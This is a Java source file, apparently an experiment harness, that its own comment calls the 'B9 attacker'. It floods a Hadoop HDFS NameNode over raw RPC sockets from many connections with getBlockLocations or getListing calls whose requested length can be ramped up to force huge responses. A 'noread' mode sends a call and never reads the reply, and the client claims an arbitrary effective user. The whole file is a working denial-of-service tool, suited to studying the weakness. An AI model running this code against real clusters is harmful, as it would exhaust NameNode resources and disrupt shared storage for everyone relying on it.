import java.io.*;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.security.SecureRandom;
import java.util.*;
import java.util.concurrent.atomic.AtomicInteger;
import java.util.concurrent.atomic.AtomicLong;
import org.apache.hadoop.thirdparty.protobuf.ByteString;
import org.apache.hadoop.thirdparty.protobuf.CodedInputStream;
import org.apache.hadoop.thirdparty.protobuf.Message;
import org.apache.hadoop.ipc.protobuf.RpcHeaderProtos.*;
import org.apache.hadoop.ipc.protobuf.IpcConnectionContextProtos.*;
import org.apache.hadoop.ipc.protobuf.ProtobufRpcEngine2Protos.RequestHeaderProto;
import org.apache.hadoop.hdfs.protocol.proto.ClientNamenodeProtocolProtos.*;
import org.apache.hadoop.hdfs.protocol.proto.HdfsProtos.*;

/**
 * B9 attacker (design §2.5). Plain java.net.Socket, no Hadoop Client (frames built with Hadoop's generated protobuf
 * classes as U6's PipeList): --c connections, each a closed loop: send one call, read the 4-byte length and the whole
 * response (first 1 MiB parsed for the RpcResponseHeaderProto, the rest discarded), record it, send the next.
 *   --op loc  : getBlockLocations{src=--path, offset=0, length=n}
 *   --op list : getListing{src=--path, startAfter=empty, needLocation=true}
 *   --n N | --ramp n1,n2,...:S (each step S seconds; a call uses the step current when it is sent)
 *   --noread 1 : (R0 b) send one call, never read the socket, hold until stop
 *   --duration S (total seconds) | --calls M (per connection) ; --close-file F (stop when F exists)
 * The first SUCCESS response of the process is decoded whole once (block count, first/last offset, lastBlock).
 * A connection that fails reconnects after 1 s (logged). One JSON line per call / event on stdout ("t" = epoch ms).
 */
public class LocFlood {
  static PrintStream out = System.out;
  static synchronized void log(String ev, String kv) {
    out.println("{\"t\":" + System.currentTimeMillis() + ",\"ev\":\"" + ev + "\"" + (kv.isEmpty() ? "" : "," + kv) + "}");
    out.flush();
  }
  static byte[] frame(Message... msgs) throws IOException {
    ByteArrayOutputStream b = new ByteArrayOutputStream();
    for (Message m : msgs) m.writeDelimitedTo(b);
    byte[] body = b.toByteArray();
    ByteArrayOutputStream f = new ByteArrayOutputStream();
    new DataOutputStream(f).writeInt(body.length);
    f.write(body);
    return f.toByteArray();
  }

  static String host, path, op, user, closeFile; static int port;
  static long[] rampN; static long rampS; static long tStart;
  static volatile boolean stop = false; static boolean noread = false; static final AtomicInteger decoded = new AtomicInteger();
  static final String proto = "org.apache.hadoop.hdfs.protocol.ClientProtocol";

  static long currentN() {
    if (rampN.length == 1) return rampN[0];
    int step = (int) Math.min(rampN.length - 1, (System.currentTimeMillis() - tStart) / (rampS * 1000));
    return rampN[step];
  }
  static int currentStep() {
    return rampN.length == 1 ? 0 : (int) Math.min(rampN.length - 1, (System.currentTimeMillis() - tStart) / (rampS * 1000));
  }

  public static void main(String[] a) throws Exception {
    Map<String, String> o = new HashMap<>();
    for (int i = 0; i < a.length; i++) o.put(a[i].substring(2), a[++i]);
    host = o.get("host"); port = Integer.parseInt(o.getOrDefault("port", "8020"));
    path = o.get("path"); op = o.getOrDefault("op", "loc"); user = o.getOrDefault("user", "attacker");
    closeFile = o.getOrDefault("close-file", ""); noread = o.getOrDefault("noread", "0").equals("1");
    int c = Integer.parseInt(o.getOrDefault("c", "1"));
    final long calls = Long.parseLong(o.getOrDefault("calls", "0"));
    long duration = Long.parseLong(o.getOrDefault("duration", "0"));
    if (o.containsKey("ramp")) {
      String[] p = o.get("ramp").split(":");
      String[] ns = p[0].split(","); rampN = new long[ns.length];
      for (int i = 0; i < ns.length; i++) rampN[i] = Long.parseLong(ns[i]);
      rampS = Long.parseLong(p[1]);
    } else rampN = new long[] {Long.parseLong(o.getOrDefault("n", "1"))};
    tStart = System.currentTimeMillis();
    log("start", "\"host\":\"" + host + "\",\"path\":\"" + path + "\",\"op\":\"" + op + "\",\"c\":" + c + ",\"n\":\""
        + Arrays.toString(rampN) + "\",\"ramp_s\":" + rampS + ",\"calls\":" + calls + ",\"duration\":" + duration + ",\"user\":\"" + user + "\"");
    Thread[] th = new Thread[c];
    for (int i = 0; i < c; i++) {
      final int id = i;
      th[i] = new Thread(() -> conn(id, calls), "conn-" + i);
      th[i].setDaemon(true); th[i].start();
    }
    if (rampN.length > 1) {
      final int[] last = {-1};
      Thread st = new Thread(() -> { while (!stop) { int s = currentStep(); if (s != last[0]) { last[0] = s; log("step", "\"step\":" + s + ",\"n\":" + rampN[s]); }
        try { Thread.sleep(200); } catch (InterruptedException e) { return; } } });
      st.setDaemon(true); st.start();
    }
    long end = duration > 0 ? tStart + duration * 1000 : Long.MAX_VALUE;
    while (true) {
      boolean alive = false; for (Thread t : th) alive |= t.isAlive();
      if (!alive) { log("all_done", ""); break; }
      if (!closeFile.isEmpty() && new File(closeFile).exists()) { log("close_file_seen", ""); break; }
      if (System.currentTimeMillis() > end) { log("duration_end", ""); break; }
      Thread.sleep(200);
    }
    stop = true;
    log("end", "");
    System.exit(0);
  }

  static void conn(int id, long calls) {
    long done = 0; int callId = 0;
    while (!stop && (calls == 0 || done < calls)) {
      Socket s = new Socket();
      try {
        byte[] cid = new byte[16]; new SecureRandom().nextBytes(cid);
        ByteString clientId = ByteString.copyFrom(cid);
        s.connect(new InetSocketAddress(host, port), 10000);
        OutputStream os = new BufferedOutputStream(s.getOutputStream(), 65536);
        DataInputStream in = new DataInputStream(new BufferedInputStream(s.getInputStream(), 1 << 20));
        os.write(new byte[] {'h', 'r', 'p', 'c', 9, 0, 0});
        os.write(frame(RpcRequestHeaderProto.newBuilder().setRpcKind(RpcKindProto.RPC_PROTOCOL_BUFFER)
                .setRpcOp(RpcRequestHeaderProto.OperationProto.RPC_FINAL_PACKET).setCallId(-3).setClientId(clientId)
                .setRetryCount(-1).build(),
            IpcConnectionContextProto.newBuilder().setProtocol(proto)
                .setUserInfo(UserInformationProto.newBuilder().setEffectiveUser(user)).build()));
        os.flush();
        log("connected", "\"conn\":" + id + ",\"lport\":" + s.getLocalPort());
        byte[] buf = new byte[1 << 20];
        while (!stop && (calls == 0 || done < calls)) {
          long n = currentN(); int step = currentStep();
          Message req; String method;
          if (op.equals("loc")) {
            method = "getBlockLocations";
            req = GetBlockLocationsRequestProto.newBuilder().setSrc(path).setOffset(0).setLength(n).build();
          } else {
            method = "getListing";
            req = GetListingRequestProto.newBuilder().setSrc(path).setStartAfter(ByteString.EMPTY).setNeedLocation(true).build();
          }
          RequestHeaderProto rh = RequestHeaderProto.newBuilder().setMethodName(method)
              .setDeclaringClassProtocolName(proto).setClientProtocolVersion(1).build();
          long t0 = System.currentTimeMillis();
          os.write(frame(RpcRequestHeaderProto.newBuilder().setRpcKind(RpcKindProto.RPC_PROTOCOL_BUFFER)
              .setRpcOp(RpcRequestHeaderProto.OperationProto.RPC_FINAL_PACKET).setCallId(callId++).setClientId(clientId)
              .setRetryCount(-1).build(), rh, req));
          os.flush();
          if (noread) { log("sent_noread", "\"conn\":" + id + ",\"n\":" + n); while (!stop) Thread.sleep(200); return; }
          int len = in.readInt();
          long t1 = System.currentTimeMillis();
          boolean decodeWhole = false; byte[] whole = null; int head;
          if (decoded.get() == 0 && len < Integer.MAX_VALUE - 8) {
            synchronized (decoded) { if (decoded.get() == 0) { decoded.set(-1); decodeWhole = true; } }
          }
          if (decodeWhole) { whole = new byte[len]; in.readFully(whole); head = Math.min(len, buf.length); System.arraycopy(whole, 0, buf, 0, head); }
          else { head = Math.min(len, buf.length); in.readFully(buf, 0, head); }
          // the header is parsed from the first chunk before the rest of the body reuses the buffer
          RpcResponseHeaderProto h = RpcResponseHeaderProto.parseDelimitedFrom(new ByteArrayInputStream(buf, 0, head));
          if (!decodeWhole) { long left = len - head;
            while (left > 0) { int r = in.read(buf, 0, (int) Math.min(left, buf.length)); if (r < 0) throw new EOFException("mid-body"); left -= r; } }
          long t2 = System.currentTimeMillis();
          String st = h.getStatus().toString();
          String extra = "";
          if (h.getStatus() != RpcResponseHeaderProto.RpcStatusProto.SUCCESS)
            extra = ",\"exc\":\"" + h.getExceptionClassName() + "\",\"msg\":\"" + String.valueOf(h.getErrorMsg()).replace('"', '\'').replace('\n', ' ').substring(0, Math.min(160, String.valueOf(h.getErrorMsg()).length())) + "\"";
          log("call", "\"conn\":" + id + ",\"step\":" + step + ",\"n\":" + n + ",\"t0\":" + t0 + ",\"first_byte_ms\":" + (t1 - t0)
              + ",\"ms\":" + (t2 - t0) + ",\"len\":" + (len + 4) + ",\"status\":\"" + st + "\"" + extra);
          if (decodeWhole) {
            if (h.getStatus() == RpcResponseHeaderProto.RpcStatusProto.SUCCESS) { decodeFirst(whole, len); decoded.set(1); }
            else decoded.set(0);
            whole = null;
          }
          done++;
        }
      } catch (Throwable e) {
        log("conn_error", "\"conn\":" + id + ",\"done\":" + done + ",\"err\":\"" + e.getClass().getName() + ": " + String.valueOf(e.getMessage()).replace('"', '\'') + "\"");
        try { Thread.sleep(1000); } catch (InterruptedException ie) { return; }
      } finally {
        try { s.close(); } catch (IOException e) { }
      }
    }
  }

  static void decodeFirst(byte[] body, int len) {
    try {
      CodedInputStream ci = CodedInputStream.newInstance(body, 0, len);
      ci.setSizeLimit(Integer.MAX_VALUE);
      int hl = ci.readRawVarint32(); ci.skipRawBytes(hl);
      int bl = ci.readRawVarint32();
      ci.pushLimit(bl);
      LocatedBlocksProto lb;
      String what;
      if (op.equals("loc")) {
        GetBlockLocationsResponseProto r = GetBlockLocationsResponseProto.parseFrom(ci);
        lb = r.getLocations(); what = "loc";
      } else {
        GetListingResponseProto r = GetListingResponseProto.parseFrom(ci);
        DirectoryListingProto dl = r.getDirList();
        what = "list entries=" + dl.getPartialListingCount() + " remaining=" + dl.getRemainingEntries();
        lb = dl.getPartialListingCount() > 0 ? dl.getPartialListing(0).getLocations() : null;
      }
      if (lb == null) { log("decoded", "\"what\":\"" + what + "\",\"blocks\":0"); return; }
      int nb = lb.getBlocksCount();
      LocatedBlockProto f = nb > 0 ? lb.getBlocks(0) : null, l = nb > 0 ? lb.getBlocks(nb - 1) : null;
      String host0 = (f != null && f.getLocsCount() > 0) ? f.getLocs(0).getId().getHostName() : "";
      log("decoded", "\"what\":\"" + what + "\",\"blocks\":" + nb + ",\"fileLength\":" + lb.getFileLength()
          + ",\"first_offset\":" + (f == null ? -1 : f.getOffset()) + ",\"last_offset\":" + (l == null ? -1 : l.getOffset())
          + ",\"first_blk_bytes\":" + (f == null ? -1 : f.getB().getNumBytes()) + ",\"locs_first\":" + (f == null ? 0 : f.getLocsCount())
          + ",\"has_lastBlock\":" + lb.hasLastBlock() + ",\"isLastBlockComplete\":" + lb.getIsLastBlockComplete()
          + ",\"dn_hostname\":\"" + host0 + "\",\"serialized_per_block\":" + (nb > 0 ? String.format("%.1f", (double) len / nb) : "0"));
    } catch (Throwable e) {
      log("decode_error", "\"err\":\"" + e.getClass().getName() + ": " + String.valueOf(e.getMessage()).replace('"', '\'') + "\"");
    }
  }
}
